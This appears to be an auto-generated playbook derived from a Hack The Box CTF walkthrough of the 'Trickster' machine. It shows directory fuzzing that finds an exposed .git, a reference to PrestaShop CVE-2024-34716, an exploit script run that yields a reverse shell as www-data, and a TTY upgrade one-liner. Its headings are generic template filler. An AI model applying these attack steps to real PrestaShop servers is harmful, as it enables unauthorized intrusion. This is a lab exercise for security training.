# Redirecting...

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-29B64556727E3954`
> Repository: jesusgavancho/ctf11
> Original path: Hackthebox/Soluciones/Machines/Medium/Trickster/Walkthrough.md
> Source: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Medium/Trickster/Walkthrough.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** CTF 11
**Difficulty:** 

## Description

Public ctf 11 write-up for Redirecting....

## Concept

Public ctf 11 write-up for Redirecting....

## Objective

Reproduce the documented solution for Redirecting... and recover the flag.

## Prerequisites

- Install: apt-get install libcap2-bin

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

nmap, ffuf, dirb, curl, netcat, python, file, git, docker

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

Documented artifact:
Store information

Trickster Store 
United States 
Email us: [admin@trickster.htb](mailto:admin@trickster.htb)

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
ffuf -u http://shop.trickster.htb/FUZZ -w /usr/share/wordlists/dirb/common.txt -fc 403

.git/HEAD [Status: 200, Size: 28, Words: 2, Lines: 2, Duration: 32ms]
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

Documented artifact:
CVE-2024-34716 – The Deceptive PNG Trap: Breaking Down the PNG-Driven Chain from XSS to Remote Code Execution on PrestaShop (<=8.1.5)
https://ayoubmokhtar.com/post/png_driven_chain_xss_to_remote_code_execution_prestashop_8.1.5_cve-2024-34716/

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```bash
python3 -m http.server 80

python3 exploit.py
[?] Please enter the URL (e.g., http://prestashop:8000): http://shop.trickster.htb
[?] Please enter your email: wither@trickster.htb
[?] Please enter your message: hello
[?] Please provide the path to your HTML file: ./exploit.html
[X] Yay! Your exploit was sent successfully!
[X] Once a CS agent clicks on attachement, you'll get a SHELL
```

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

**Expected:** connect to [{target_ip}] from (UNKNOWN) [{target_ip}] 52956
Linux trickster 5.15.0-121-generic #131-Ubuntu SMP Fri Aug 9 08:29:53 UTC 2024 x86_64 x86_64 x86_64 GNU/Linux
 08:18:29 up 2:46, 1 user, load average: 0.10, 0.11, 0.18
USER TTY FROM LOGIN@ IDLE JCPU PCPU WHAT
james pts/0 {target_ip} 07:41 3:41 0.07s 0.07s -bash
uid=33(www-data) gid=33(www-data) groups=33(www-data)
/bin/sh: 0: can't access tty; job control turned off
$

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

Documented artifact:
upgrade to PTY
python3 -c 'import pty;pty.spawn("bash")'
^Z
stty raw -echo; fg

## Source

- Repository: `jesusgavancho/ctf11`
- Path: `Hackthebox/Soluciones/Machines/Medium/Trickster/Walkthrough.md`
- Commit: `01e0979f6ff8b9a2c2e1c1184691caa743fb06ba`
- URL: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Medium/Trickster/Walkthrough.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
